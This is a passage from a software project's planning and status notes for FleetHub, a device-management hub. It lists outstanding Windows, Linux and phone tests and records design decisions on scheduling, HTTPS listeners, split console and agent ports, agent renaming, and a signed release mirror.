the `android` workload is missing here. Its change is one lambda in `AgentService.cs`. **Order
switch stays off until the agents sign** (see #29).
- **Cut Windows agent 3.44.0** (`agent/release.ps1 -Version 3.44.0`) and **Linux 0.4.0**: both
  sign `/api/report`, and Windows also re-secures `agent.json`.
- **Cut Android 0.3.0** (`agent-android/release.ps1 -Version 0.3.0 -NotesFile
  .\release-notes\0.3.0.md`) **after hub 1.158.0 is deployed**. It now also carries code
  enrollment, the new setup screen and icon, restart, the Wake-on-LAN relay, APK installs and the
  network/posture blocks (#23, *0.3.0*). This machine has the workload now, under
  `D:\tools\dotnet10` with the SDK in `D:\tools\android-sdk`. Then, on a phone: launcher icon;
  no keyboard on launch; enrol with an Onboarding code; Grant location → Locate → pin on the Map;
  on a device owner, a restart, an APK deploy, and a wake relayed from the phone; the phone's
  Security posture card shows three checks.
- **Then turn on Settings → Security → Only accept telemetry from enrolled agents**, once
  Administration → Onboarding → *Machines reporting without enrollment* is empty.
- **Publish the hub 1.144.0 release** with `deploy/docker/release-notes/1.144.0.md`, which
  says the switch is off and when to turn it on.
- **One real onboarding on a clean Windows VM through each path**, the `.cmd` and the one-liner.
  Expect the PC to appear online, no `EnrollmentSecret` under `HKLM\SOFTWARE\FleetHub\Agent`, and
  `icacls %ProgramData%\FleetHub\Agent\agent.json` to show only SYSTEM and Administrators.
  SmartScreen will warn on the downloaded `.cmd`; check the wizard's hint matches what Windows
  says.

**9. Agent service renamed to `FleetHubAgent`, owed on Windows.** Built 2026-10-12 (hub
1.145.0; agent half rides in 3.44.0 with item 8). The installer is served from `main`, so the
migration is live for anyone re-running it the moment this merges. Nothing here has touched a
real SCM yet. On a Windows VM with a **3.43.0 install registered as `TempMonitorAgent`**:
- **Re-run `agent-install.ps1`.** Expect exactly one agent service, `FleetHubAgent`
  (`sc query TempMonitorAgent` -> 1060), `sc qfailure FleetHubAgent` showing restart x3 @ 60s,
  and the PC still online in the console under the same agent id.
- **Self-update after the migration** (point it at a beta, or wait for 3.44.0) and confirm
  the exit-17 restart brings `FleetHubAgent` back -- this is the recovery-actions path.
- **The failure path:** make `New-Service` fail (pre-create a `FleetHubAgent` marked for
  deletion, e.g. `sc delete` it with `services.msc` open) and confirm the installer stops with
  `TempMonitorAgent` running again, not with no service.
- **`-Uninstall`** on a migrated PC and on an un-migrated one: no agent service left either way.
- **Onboarding** on a clean VM ends with `FleetHubAgent` running.

**10. Deleting a device uninstalls its agent (#30), owed on Windows and Linux.** Built
2026-10-12 (hub 1.146.0). It ships in Windows 3.44.0 and Linux 0.4.0 together with items 8 and
9. Nothing has removed a real agent yet. On a VM with each agent installed:
- **Delete it from Devices with the box ticked.** Within about 30 seconds:
  - the agent service is gone;
  - `C:\Program Files\FleetHub\Agent` and `%ProgramData%\FleetHub` are gone (Linux:
    `/opt/fleethub`, `/var/lib/fleethub`, `/etc/fleethub` and the unit);
  - `schtasks /query /tn FleetHubAgentUninstall` finds nothing.
- **The same with the PC switched off before the delete.** It should uninstall within a minute
  of being switched back on.
- **Unticked:** the agent re-enrolls and the PC reappears, as it did before.
- **A remote session open while deleting:** the helper in the user's session may hold files in
  the install directory. Note what is left behind.

**11. Remote view on a phone (issue #133), owed on an iPhone.** Built 2026-10-15 (hub 1.150.0)
from a Linux container: `tests/test_remote_touch.py` drives `remote-touch.js` with fake pointer
events under node, but no real touch has reached it. On an iPhone, in Safari, on the Remote page:
- **Fullscreen** covers the sidebar and topbar too, and **Exit fullscreen** brings them back.
  Navigate away while fullscreen and come back: the page must not open covering the window.
- A pinch zooms the **picture**, not the page, and two fingers pan it.
- One finger moves the drawn cursor; a tap clicks where the **cursor** is, once (not also
  under the finger); two fingers tapped right-click; hold then drag moves a window.
- The same on an iPad (which takes the native, prefixed fullscreen path), and a desktop
  browser's mouse is unchanged.
- **Keyboard (hub 1.151.0, issue #138):** the keyboard button opens the iPhone's keyboard on
  the first tap; typing `@`, `ä` and Backspace reaches the PC; the key strip sits **above** the
  keyboard, not under it (the `visualViewport` lift -- emulation cannot open a real keyboard);
  on a phone narrower than 375px the strip swipes sideways; Ctrl then a selects all;
  autocorrect does not retype words (an `insertReplacementText` would be typed AFTER the word,
  not over it); pasting text reaches the PC; and the same on Android with GBoard (the composition path).

**12. Remote input on the screen being watched (issue #138), owed in a live session.** Fixed
2026-10-16 in the agent only (no hub change, no wire change -- an agent **PATCH**, rides in the
next release). Capture, input and the monitor dropdown each numbered the screens with a
different Windows enumeration (DXGI, `EnumDisplayMonitors`, `EnumDisplayDevices`), and on a
desk laid out 2 - 1 - 3 the orders disagree: the operator watched one screen and clicked on its
neighbour. Now `DxgiOutputs` is the only numbering, the capture tells input the GDI device name
of the output it really opened (fallback included), and input maps onto that monitor by name.
Rejected: sorting the list left-to-right so the console's 1-2-3 matches the desk -- it would move
every existing monitor choice to a different screen, and the console's labels still would not be
Windows' own display numbers (that needs names on the wire, an agent MINOR). Checked on a
three-monitor workstation that DXGI lists `DISPLAY1, 2, 3` while `EnumDisplayMonitors` lists
`DISPLAY2, 1, 3` -- the exact mismatch -- and that the two agree on device names; not yet
checked with a real session. On a PC with three monitors in a non-default order:
- Pick each screen in the viewer and click a corner of the picture: the pointer lands on **that**
  screen's corner, from a desktop browser and from a phone.
- Lock the PC (Win+L) and repeat on the lock screen, then sign back in.
- A PC with two GPUs: every screen the dropdown offers opens, and none silently shows another.

**13. The ticket tray (#31), owed on Windows as SYSTEM.** Built 2026-10-16 on PR #146 beside
the hub half: hub 1.152.0 first, then the next agent MINOR after 3.44.0. 672/672 agent tests pass
on Windows, including a real named-pipe round trip (`TicketPipeTests`: the SID on a filed ticket
is the connecting process's, never the frame's) and the two windows built on an STA thread. **Not
yet run as a service:** the pipe server has only ever been the test process, never LocalSystem
in session 0, and the tray has never been started by `UserSessionLauncher`. The screen-capture
test skipped itself, because the desktop was locked during the run (BitBlt answers access denied
then, correctly). On one PC, after the release:
- Settings -> Tickets -> *Keep the ticket tray running on PCs* on; within ~10 s an icon appears
  for the signed-in user, `companion.log` says *Started the ticket tray*, and Task Manager shows
  `FleetHubAgent.exe` under **that user**, not SYSTEM.
- Report a problem on a two-monitor desk: both screens previewed, untick one, send; the ticket
  arrives with one screenshot and the reporter is the signed-in account.
- Reply from the console (one internal note, one not): only the second reaches *My tickets*, with
  a notification; answer from the tray and see the ticket go back to Open.
- Switch user to a second account: it gets its own tray and sees none of the first one's tickets.
- Set *domain accounts only*, sign in with a local account: no *Report a problem*.
- Switch the tray off: every icon goes within a heartbeat. Switch on, then let a self-update
  run: the tray comes back on the new build, and `.old` is gone after the next boot.
- Re-run `agent-install.ps1` with a ticket window open: the install succeeds (it stops the tray).

**14. Clipboard over Remote Desktop (issue #148), owed on Windows and a Mac.** Built
2026-10-17: hub 1.153.0 first, then the next agent MINOR (3.46.0). Agent unit tests and
`tests/test_remote_clipboard.py` (node) pass; no real clipboard has crossed a session yet. After
the release, on one PC:
- Copy in Notepad on the PC: in Chrome it is on the local clipboard at once; in Firefox
  **Copy from PC** lights up and the click puts it there.
- Copy locally, click the picture, Ctrl+V: it pastes on the PC. Again with about 50 KB of German
  text over a **forced relay** (block UDP): it arrives whole.
- View only: Ctrl+V pastes the PC's own clipboard, and **Paste to PC** is greyed out.
- Start a recording during a clipboard session: the badge still comes up. The clipboard thread
  must have initialised WinForms first, or the badge's own initialisation throws.
- From a Mac: ⌘C / ⌘V copy and paste inside the session, ⌘Tab stays on the Mac, and nothing is
  left held down on the PC afterwards (type afterwards and check no letter repeats or shortcut
  fires). Untick the box: ⌘ is the Windows key again.
- An agent at 3.45.0 shows no clipboard buttons.

**15. FleetHub owns Windows Update (issue #140), owed on Windows.** Hub 1.155.0 first, then
agent 3.47.0. Both window switches default off, so nothing changes until someone ticks one. On
one PC in a test window with both switches on:
- Within a few minutes the Patches page shows it *controlled by FleetHub*; `reg query
  HKLM\SOFTWARE\Policies\Microsoft\Windows\WindowsUpdate /s` shows `NoAutoUpdate=1` and
  `SetDisableUXWUAccess=1`; Settings -> Windows Update has no *Check for updates* / *Install*.
- As a standard user, `Install-WindowsUpdate` / `UsoClient StartInstall` installs nothing. As an
  administrator, install one KB by hand: it appears under *installed outside FleetHub*.
- Delete the two values by hand: within ~30 min (plus the next inventory report) they are back.
- On a PC with WU set by Group Policy: shown as *managed elsewhere*, keys untouched.
- Defender signatures still update on their own for a day with `NoAutoUpdate` set. If they
  do not, auto-approve definition updates on a daily window before rolling this out.
- Approve one update, let the window open: one run appears, installs it, restarts per the
  policy, and closes *applied*. A second tick in the same window makes no second run.
- Untick *Only FleetHub installs updates*: the values are removed. Uninstall the agent on an
  owned PC: the values are removed, foreign values left alone.

**16. WebRTC never connects, so every remote session rides the hub relay (#2), owed on the hub
host and its router.** Diagnosed 2026-10-22 from `remote-helper.log` on FCOM1109 (details under
#2, *Field finding 2026-10-22*). No code change: coturn is not reachable from outside the hub's
network. On the hub host:
- `wsl -d FleetHubTurn -- systemctl is-active coturn` says `active`, the `FleetHub - TURN (WSL)`
  task is **Running**, and `Get-NetFirewallHyperVRule` lets 3478 in (turn/README troubleshooting).
- The router forwards **3478/udp, 3478/tcp and 49160–49200/udp** to 192.168.1.108, the way it
  already forwards 443.
- Add `stun:stun.cloudflare.com:3478` (or any public STUN) beside the relay's own in
  **Settings → Remote Control → STUN servers**, so a TURN outage no longer takes `srflx` with it.
- Then open a session from a phone on mobile data. `remote-helper.log` should list a `relay`
  candidate of its own and one from the browser, the pill should read **Live**, not
  **Live (via hub)**, and coturn's log should count two allocations. Only then is the shared
  secret tested at all: 401s mean the hub's `.env` and `/etc/turnserver.conf` differ.

**17. Agent version pins (#21) need three agent betas, owed on the machine with the signing
key.** Hub 1.166.0 first, then cut **Windows 3.49.0**, **Linux 0.4.0** and **Android 0.4.0**
with `-Channel beta`. Those numbers are `channels.PIN_AWARE_AGENT`: if a release cuts a
different one, change the table to match it, or the console misreports which machines honour
a pin. Each release also writes `<agent>/manifests/<version>.json` (+ `.sig`), and that file is
the only thing a pin can install. Optional: backfill manifests for recent releases so the fleet
can be pinned back to them. Download the release asset and run `sign_release.py --sign-agent`
with that version, the asset url and `--manifest <agent>/manifests/<version>.json`.

**18. VMs report without a temperature, owed on the machine with the signing key.** Hub
1.168.0 first, then the Windows agent beta that carries it. It can ride the 3.49.0 beta in
item 17: the change is in `Worker.TelemetryLoopAsync`, and the hub does not gate on it, so it
needs no version constant of its own. Then the *VM reports* box in the beta list above.

**19. The Linux terminal rides Linux 0.4.0, owed on the machine with the signing key.** Hub
1.169.0 first, then the **Linux 0.4.0** beta from item 17, which now carries `shell_open` too
(`agent-linux/release.ps1 -Version 0.4.0 -Channel beta -NotesFile .\release-notes\0.4.0.md`;
the notes cover items 8, 10, 17 and this). Nothing in the hub names a version for it: the
console reads `shell_open` from the capability report, so a different version number needs no
hub change. Then the *Linux terminal* box in the beta list above. The agent's real-pty tests
(`UnixPtyTests`) return early on Windows, so they ran only through a WSL harness. Run
`dotnet test agent-linux/FleetHubAgent.slnx` once on a Linux box with the SDK.

**20. The hub's HTTPS listener needs a real Windows install.** Hub 1.170.0's `serve.py` was
run and tested on the development PC, but the installer's service path was only parsed, not
run: a fresh install on a clean VM, a re-install over a waitress hub, and `-MigrateHubServer`
with the tunnel switched. Then the *Hub 1.170.0* boxes in the beta list above.

**21. Updates through the hub (#33) ride Windows 3.54.0 and Linux 0.6.0, owed on the machine
with the signing key.** Hub 1.192.0 first, confirmed on the test hub. Then cut both on beta with
`release.ps1 -Channel beta` (3.54.0 also carries the package conditions already in its notes),
run the catch-up script from docs/installation.md once on a blocked beta PC, and tick the
*Windows agent 3.54.0 and Linux agent 0.6.0* boxes in the list above.

**22. Sign the installers, owed on the machine with the signing key and the Artifact Signing
account (PR #214).** `tests/test_script_signatures.py` reports NOT SIGNED for `install.ps1`,
`agent/install/agent-install.ps1` and `agent-linux/install/install.sh.sig` until this is done --
by design, since a skip would also pass a deleted signature. Set up
`tools/codesign.ps1 -Check`, then `tools\codesign.ps1 -Path install.ps1,agent\install\agent-install.ps1`
and `python tools/sign_script.py agent-linux/install/install.sh`, and commit the three to PR
#214's branch. **Sign before #214 merges**, so `main` never carries the red suite; stage 2 (the
downloaders checking these signatures) only after the signed files are on `main`.

---

## 🚧 Schedules -- backups, rules, scripts, reports and discovery at set times   ·   phase 1 (backups) hub 1.171.0   ·   `schedule_spec.py`, `schedules_web.py`, `static/js/schedule-picker.js`

Asked for on 2026-10-29: "let me run Rules, Backups etc on a schedule or on cron timers".
Until then the hub had two ideas of time -- an interval counted from the last attempt
(backups) and the weekly maintenance window (patches) -- and neither could say "every night
at 02:00". The interval drifts later by however long each run took to be noticed.

**One spec module, storage in each feature.** `schedule_spec.py` is Flask-free and owns no
table: it validates a spec (`weekly` days + times, `interval`, `cron`, and for spans
`window`) and answers the two questions a scheduler asks, `latest_slot` ("has a slot passed
since I last ran?") and `next_fires`. Each feature keeps its spec on its own row or setting,
next to its own history, target model and permission gate. The console has one picker,
`schedule-picker.js`, which shows a server-computed preview in **hub** time -- the browser
never computes a next run, because it may be in another zone.

**What a late slot does is per feature, decided from stored state** (so "the hub was down"
and "the tick ran 40 s late" are the same case):

| Job | A slot that was missed |
|---|---|
| Hub DB backup, PC file backups | runs once, late (a late backup is still worth having) |
| Timed rule (phase 2) | runs only within the rule's grace (default 15 min); otherwise recorded as missed |
| Scheduled report (phase 4) | runs if within 24 h, otherwise recorded as missed |
| Scheduled discovery (phase 5) | 30 min grace, otherwise skipped |

Saving or re-enabling a schedule arms it at that moment, so saving "Sundays 03:00" on a
Wednesday never fires anything at once.

**Phases**, one PR into `beta` each:
1. ✅ **Foundation + backups** (hub 1.171.0): the spec module, `POST /api/schedules/preview`,
   the picker, a `schedule` settings type, and `backup.hub_schedule` /
   `backup.files_schedule`. Unset means "use the interval", so no hub changes behaviour on
   update. A never-run hub still backs up at once when enabled.
2. 📋 **Timed rules**: `trigger: schedule` on a rule, with the condition optional and checked
   at fire time. Scripts and saved commands on a schedule are timed rules, not a new
   entity, so they inherit targets, scope, the command kill switch, `issue_commands`, the
   cooldown floor, `max_targets_per_tick` and `rule_fires` history. This resolves the
   drafter's *A schedule is not a rule* item below. `RULE_FORBIDDEN_COMMANDS` does not
   change: `reboot`, `shutdown` and `run_script` were never in it.
3. 📋 **Active hours** on condition rules: the window gates only the firing step;
   `matched_since` keeps counting outside it.
4. 📋 **Scheduled reports**, emailed, behind a new `schedule_reports` capability.
5. 📋 **Scheduled discovery**, off by default behind a fleet switch, at most every 6 h, and
   only on a subnet still on that machine's adapters at fire time -- the narrowed form of
   #18's "no schedule" decision.
6. 📋 **A /schedule overview**: read-only agenda for the next 7 days, plus recent misses.

**Rejected:**
- *A central jobs table* with a polymorphic payload. Each feature already has its own
  history, targets and gate; a central table would need its own copy of every gate, which
  is a second way around each one.
- *croniter / APScheduler.* A new dependency in a hub that self-updates by copying files, for
  ~200 lines, and neither knows Monday-first masks, windows or an injected clock.
  APScheduler would be a second scheduler beside the `tick()` threads.
- *A seconds field, `@reboot`, Quartz `L W # ?`.* Seconds mean nothing against a 15-60 s
  tick; `@reboot` means nothing on a hub that restarts on every update; Quartz is a dialect
  operators would have to look up.
- *Per-machine time zones.* One helpdesk, one clock, as patches.py already decided.
- *Turning `*_interval_hours` into a spec.* It has been an int in every settings table since
  1.28.0; a second key that overrides it is no migration at all.

---

## 🚧 Hub listener moved to HTTPS on 29443   ·   hub 1.170.0 (new installs only)

**Why.** The hub listened on plain HTTP on 3001, which IANA assigns to `origo-native`
(OrigoDB). The new port was chosen against the IANA service-name and port-number registry
(CSV, 2026-10-28): **29443** sits inside **29170-29998**, the largest unassigned block in the
registered range with no "unauthorized use" note, clear of the Windows ephemeral range
(49152+), of Windows' excluded port ranges on the dev PC, and of the TURN relay's ports. At
the same time the hub now serves **HTTPS itself**, so the tunnel's or proxy's hop to it is
encrypted too, not only the public side.

**How.** `hub/serve.py` runs cheroot with its built-in ssl adapter: the same 128-thread pool,
a 120 s socket timeout and the 1 GB body cap waitress used to impose without anyone choosing
it. `hub/tls.py` generates a self-signed EC certificate on first start under `<state>/tls/`
and never overwrites an existing pair, so an operator's own PEM (`-HubTlsCert` / `-HubTlsKey`,
or `FLEETHUB_TLS_CERT` / `FLEETHUB_TLS_KEY`) is safe.

**New installs only.** A self-update never rewrites the WinSW service, so existing hubs keep
`waitress-serve --port=3001`, and waitress stays in `requirements.txt` for them. A re-install
over such a hub keeps it as well; `install.ps1 -MigrateHubServer` is the deliberate move,
because it has to happen together with the tunnel/proxy origin change. The Docker image
defaults to the old 3001/plain listener for the same reason, since a pull replaces the image
but not the operator's `.env`; `example.env` opts new deployments in.

**Rejected.**
- *A bundled Caddy/nginx in front of a loopback-only waitress.* That is a second service to
  install, update and supervise on Windows, plus a sidecar in Docker, for what one in-process
  ssl adapter does.
- *Moving every hub on update.* The console would go dark until someone changed the tunnel.
- *3001 as it was.* It is assigned to another product.
- *29170, the start of the free block.* Rejected for 29443, whose suffix says HTTPS, now that
  the hub really serves it.
- *Generating the certificate with `New-SelfSignedCertificate`.* It is Windows-only and
  exports PFX, which cheroot cannot load without openssl.

**Still open:** the Windows installer path (*Owed locally* item 20) and the beta boxes above.

---

## 🚧 Console and agent channel on separate listeners   ·   hub 1.188.0 (opt-in)   ·   `agent_listener.py`, `serve.py`

**Why.** One listener served everything, so the public hostname that agents on internet PCs
need also published the console's sign-in page, the operator API and Socket.IO. The
operator wanted the console off the internet without cutting off PCs outside the network.

**How.** `FLEETHUB_AGENT_PORT` makes `serve.py` start a second cheroot server **in the same
process**, over the same WSGI application wrapped in `agent_listener.AgentSurfaceFilter`.
That filter serves only the agent surface (`/api/agent/*`, `/api/report`, the onboarding
wizard with its scripts and nine static files, `/provisioning/apk/*`, `/api/peer/*`) and
answers everything else with a `404` before Flask sees it. Paths are matched by whole segments,
and traversal shapes are refused outright. nginx publishes the agent port under the unchanged
`HUB_URL`, so **no agent changes**. The new `CONSOLE_URL` (default `HUB_URL`) takes over every
browser-facing use of the old single URL: the cookie's `Secure` flag, the Socket.IO CORS
origin, the OAuth/OIDC `redirect_uri`, invite links and the assistant's links. Everything
handed to an agent, an enrolling PC, a device or a peer keeps `HUB_URL`, because the agent
attaches its bearer only to its own `FLEETHUB_HUB` origin (`IsHubUrl`). Each listener has its
own 128-thread pool, so held agent long-polls no longer compete with console tabs.
`tests/test_agent_listener.py` walks the live url_map and the agents' own path literals, and
fails if a new route outside `/api/agent/` and `/api/peer/` becomes public without a decision.

**Decisions.** Agents keep today's public address, because the hub cannot repoint an agent
(#15, `RuntimeConfig.cs`). The agent port also serves onboarding, APK provisioning and the peer
API, so remote enrolment and cross-hub sharing keep working from outside. Unset means no split,
so no existing hub moves on update. A malformed agent port stops the hub rather than falling
back to one listener.

**Rejected.**
- *A second OS process for agents.* The remote relay, PTY, folder copy, command wakeups, the
  Socket.IO emits from `after_request` and the schedulers all live in process memory. The
  hub runs as one process for that reason.
- *A second Flask app holding the agent blueprints.* `fleet`, `files`, `backups`, `bios`,
  `remote`, `tickets` and others mix agent and operator routes on one blueprint. The clean
  boundary is the path, not the blueprint.
- *nginx `location` rules alone.* One mistyped block re-exposes the console with no symptom.
  They stay documented as an optional second layer.
- *Moving agents to a new hostname.* There is no remote way to change `FLEETHUB_HUB`, so every
  PC would need a reinstall.
- *VPN for agents.* PCs outside the network without a tunnel are the case this is for.
- *mTLS or certificate pinning for agents.* They are separate decisions. Neither is needed to
  take the console off the internet, and pinning would tie the fleet to one certificate.

**Still open:** the test-hub boxes in *Waiting for confirmation*.

---

## ✅ Agent service renamed to `FleetHubAgent`   ·   hub 1.145.0 + agent 3.44.0

The Windows service was still `TempMonitorAgent` after the FleetHub rename, because the
installer said the registration and the binary had to be renamed in lockstep. **They do not**:
for an own-process service the SCM ignores the name the process hands
`StartServiceCtrlDispatcher`, so `ServiceName` in `Program.cs` is cosmetic (it names the event
log source) and a 3.43.0 binary runs unchanged as `FleetHubAgent`. The owner asked for the
rename on 2026-10-12; it covers the **service name only**. The exe (`TempMonitorAgent.exe`),
namespaces, csproj and legacy `Program Files` / `ProgramData` / registry paths keep their
names, and none of them had to move.

**Fresh installs register `FleetHubAgent`. An existing install migrates when
`agent-install.ps1` runs on it again** -- by a technician, `install.ps1` or onboarding (which
runs the installer). PCs nobody re-installs stay `TempMonitorAgent`, and that is deliberate:
the binary does not care, so the fleet is allowed to stay mixed. Same shape as the hub's
`TempMonitorHub` -> `FleetHub - Hub` rename. Migration order in the installer: stop the old
service and wait for Stopped; create the new one and set its recovery actions; only then
delete the old one; start the new one. A failed registration restarts the old service and
stops. Uninstall removes both names. The watchdog guard (hub `PROTECTED_SERVICES` and agent
`WatchdogGuard`) refuses both, and `onboard.ps1` restarts whichever exists.

*Rejected:*
- **The agent migrating itself during self-update.** It would reach the whole fleet unattended,
  and every way it can go wrong ends with a PC offline that only a desk visit fixes. A running
  service that deletes itself is only *marked* for deletion, and the SCM will neither start nor
  run recovery on a service so marked, so the exit-17 restart leaves a dead agent. Creating the
  new service first and then exiting lets the old one's recovery restart it a minute later
  beside the new one -- two agents on one identity, one state dir and one update dir. Avoiding
  both needs a detached helper outliving the service: new code on the most dangerous path,
  testable only on Windows, for a cosmetic gain.
- **Keeping `TempMonitorAgent` everywhere.** The owner asked for the rename, and fresh installs
  should not keep minting the legacy name.
- **A hub-pushed re-run of the installer** to migrate the fleet at once. Possible later through
  `run_script`, but it is the self-migration above with an extra hop, and nothing needs it.

---

## 🚧 Agent exe renamed to `FleetHubAgent.exe`   ·   hub 1.148.0 + agent (next release)

The service rename left the binary as `TempMonitorAgent.exe`, and a PC re-installed through
onboarding on 2026-10-13 still showed that name; the owner asked for the exe to follow. **Only
the file name moved:** `<AssemblyName>` is `FleetHubAgent`, while the namespaces, the csproj and
its folder keep `TempMonitorAgent` -- nothing outside the build sees them.

**Same rule as the service: the installer renames, self-update does not.** `agent-install.ps1`
installs `FleetHubAgent.exe`, re-points the service at it, and only then removes an existing
`TempMonitorAgent.exe` (stopping any per-session helper still running from it first; a file it
cannot delete is a warning, never a failed install). Self-update was already name-agnostic --
it writes each new build over `Environment.ProcessPath` -- so a PC nobody re-installs keeps
`TempMonitorAgent.exe` and runs the new build under it. Nothing finds the agent by file name:
helpers are started from the service's own path, the self-uninstaller deletes the whole install
directory, and the service's `binPath` is the record of which name a PC has. **Anything that
names the agent's process must accept both**, which today is the kill-protection list on the hub
(`processes.PROTECTED_PROCESSES`) and the agent (`ProcessGuard`).

The installer comes from `main` while the binary comes from the signed release, so this takes
effect for new installs as soon as it merges, still carrying agent 3.44.0. That build protects
only `tempmonitoragent` itself; the hub's list is the guard for a `FleetHubAgent.exe` until the
next release, which is why the hub moves in the same change. No `MIN_*` gate: nothing changed on
the wire.

*Rejected:*
- **No registry record of the exe path.** Offered by the owner, and not needed: the service's
  `binPath` already says which exe a PC runs, and nothing else looks.
- **Self-update renaming the exe.** It would swap the binary under a new name and re-point the
  service from inside the running service -- the self-migration rejected for the service rename
  above, for the same reasons.
- **Renaming the project and namespaces too.** Hundreds of files of churn for a name only
  developers read.

**Owed on Windows:**
- **A fresh install** through onboarding: `C:\Program Files\FleetHub\Agent\FleetHubAgent.exe`,
  service `FleetHubAgent` pointing at it, and the process listed as `FleetHubAgent` with no End
  button on the machine's Processes card.
- **A re-install over a `TempMonitorAgent.exe`** with a remote session open, so a helper is
  running from the old exe: the old file is gone afterwards (or one warning names it), and the
  service runs the new one.
- **Next agent release:** `release.ps1` now publishes `FleetHubAgent.exe`; check the asset name
  on the release and that a PC still on `TempMonitorAgent.exe` self-updates and keeps that name.

---

## 🚧 33. Agent downloads through the hub -- installs and updates on PCs without internet   ·   phase 1 **hub 1.192.0** · phases 2-3 built, unreleased: Windows agent 3.54.0 + Linux agent 0.6.0   ·   `release_mirror.py` / `release_mirror_web.py`

**The problem, found in the field on 2026-11-26.** An onboarding run against FSUP1109 through
`Invoke-Command` reached the hub, downloaded `onboard.ps1`, and then failed at "Installing the
FleetHub agent" with *Unable to connect to the remote server*. The site blocks internet by
default and allows it per user. The PC could reach `agents.ccmf.com.py` but not
`raw.githubusercontent.com`, where `AGENT_INSTALLER_URL` points. A remoting session cannot
carry the operator's internet allowance (a network logon, the Kerberos double hop, and a
firewall that maps users to IPs all see FSUP1109, not the operator), so `-Credential` does not
help.

**The bigger half of the same problem: a PC can't update without GitHub.** Even an onboarding
that succeeds (run at the console instead) leaves an agent that runs as LocalSystem and reads its
manifest from `raw.githubusercontent.com` and its binary from GitHub releases
(`AgentConfig.StableManifestUrl`; the Linux agent the same). Per-user internet does not cover
SYSTEM. A failed update check is silent by design, so such a PC simply stays on the version it was
installed with, forever, with no alert. Today the only fix is a per-machine firewall exception
for four GitHub hosts on every managed PC.

### The design in one sentence

**The hub keeps a copy of the signed release files and serves them, and every agent and installer
tries GitHub first and falls back to its own hub.** The hub is a dumb mirror, not a new trust
root.

### Why this keeps the release trust root intact

The agent already trusts no download source. It verifies the manifest's Ed25519 signature
against `UpdatePublicKeyHex`, compiled in, over the exact bytes, and then accepts the binary only
if its SHA-256 equals the **signed** value (`Update/SelfUpdater.cs` steps 1-6;
`agent-install.ps1` does the same in PowerShell). Where the bytes come from is therefore not a
security property, and a compromised hub that serves altered files gets them refused exactly as
a compromised GitHub would.

Two rules keep the #21 argument ("the hub sends a NAME, never a URL") true:
- **The fallback address is not supplied by the hub at runtime.** The agent builds it as
  `HubBase` + a compiled-in path + the compiled-in file name. `HubBase` is the agent's own local
  configuration and already decides where telemetry and commands go. Nothing in a hub response
  can name a download location, and `RuntimeConfig`'s allow-list is unchanged.
- **From the mirror, the agent ignores the manifest's `url` field** and fetches the binary from
  the mirror's path for that version. The SHA-256 check is what makes the binary trustworthy, not
  its address, so substituting the address loses nothing.

**What a malicious hub can still do: withhold updates.** It can keep serving an older, validly
signed manifest. It cannot downgrade anything, because every updater installs only a strictly
newer version, and it can already hold a machine back with a pin (#21). So this adds no power,
but SECURITY.MD must say it in the same change.

### Phase 1 · hub only -- the mirror, and onboarding that uses it

- **`release_mirror.py` / `release_mirror_web.py`** (a new pair, per the hub convention). The
  sync rides on the existing version watcher, which already GETs every channel's agent manifest
  every 15 minutes (`AGENT_MANIFEST_URLS`). When a manifest changes, the hub fetches its `.sig`,
  **verifies the signature itself before keeping anything**, then downloads the binary and keeps
  it only if the signed SHA-256 matches. A mirror that holds a file the agents would refuse is a
  fleet that fails at the second source too, so the hub uses the same checks as the agents and
  doesn't defer them to the agents alone.
- **What it keeps:** Windows and Linux, stable and beta, plus the per-version manifest of every
  version a pin currently names (`agent/manifests/`, `agent-linux/manifests/`), plus
  `agent-install.ps1` and `install.sh` from `main`. Anything no channel or pin names is deleted
  after the next sync. That is two platforms times (two channels + pins), each a self-contained
  binary -- **measure it before shipping**, but expect a few hundred MB at most. It lives in the
  hub's data directory, which the container already keeps on a volume.
- **Bytes on disk and on the wire are exactly the bytes GitHub served.** Written and served in
  binary mode, never through a text path. A signature covers exact bytes, and a rewritten line
  ending is indistinguishable from tampering (the `.gitattributes` rule, again).
- **Routes under `/api/agent/dist/<platform>/...`**, so the agent listener (hub 1.188.0) serves
  them through its existing `/api/agent/` prefix and an internet-facing hub can mirror for
  internet agents without exposing the console. **They are unauthenticated on purpose:** the files
  are public on GitHub, the signature protects them, and an installer has no credential yet. The
  route docstring must say so, because `agent_listener.py` warns that its filter is never a gate.
- **Onboarding stops fetching the installer from GitHub.** `onboard.ps1` and `onboard.sh` fetch it
  from `<hub>/api/agent/dist/...`. This adds no trust: the hub already serves the onboarding
  script that runs elevated, so a hub that could forge the installer could already forge the
  script that runs it. The installer gets `-MirrorUrl` (`FLEETHUB_MIRROR_URL` for `install.sh`,
  an environment variable for the #29 reason: an older `install.sh` dies on an unknown flag). It
  tries GitHub, then the mirror, for the manifest and the binary.
- **Settings → a mirror status line:** the last sync, what it holds and its size, and the last
  error. Without it, a hub that can't reach GitHub itself would mirror nothing and nobody would
  know until an onboarding failed.
- **This phase alone fixes onboarding on a blocked PC**, but not its updates. That is phase 2.

### Built · hub 1.192.0 -- phase 1: the mirror, and onboarding that uses it

Built as planned above, with these differences, each decided while building it:
- **Its own thread, not a step in the version watcher.** The first sync downloads two or three
  self-contained agents, and the version hints must not wait behind that. Same 15-minute cadence.
- **Two route shapes instead of `/<platform>/...`:** `/api/agent/dist/repo/<repository path>`
  for manifests, signatures and installers, and `/api/agent/dist/bin/<sha256>` for binaries. A
  client swaps `https://raw.githubusercontent.com/<repo>/main/` for `<hub>/api/agent/dist/repo/`
  and changes nothing else, and a binary is fetched by the hash the signed manifest already
  gave it, so the hub never names a location. Storage is content-addressed under
  `logs/release_mirror/blobs/`, with an atomically replaced `index.json`; only paths in the
  index resolve, so a request path never touches the filesystem.
- **PawnIO moved from phase 2 into this phase.** Building it showed `agent-install.ps1` dies when
  the PawnIO download fails, so a blocked PC could not be onboarded without it. It is now pinned
  by SHA-256 in the installer and in `release_mirror.PAWNIO_SHA256` (a test fails if they
  differ), fetched from GitHub then the hub, and a missing or mismatched PawnIO installs the
  agent without sensors instead of failing. It runs from a SYSTEM/Administrators-only folder,
  no longer `%TEMP%`.
- **The Linux unit file is mirrored too.** `install.sh` fetches it from `main`, which would have
  been the same dead end as PawnIO.
- **The status is a card on Administration → Onboarding, not a line in Settings.** That page is
  where an onboarding that failed on *Unable to connect* sends an operator. The setting itself
  (`fleet.release_mirror`, **on by default**) is in Settings → Fleet; turning it off makes the
  routes 404 at once and deletes the copy on the next round.
- **The installer address travels as `FLEETHUB_MIRROR_URL` on Windows too.** `agent-install.ps1`
  also takes `-MirrorUrl` (defaulting to the variable) for a technician, but the onboarding
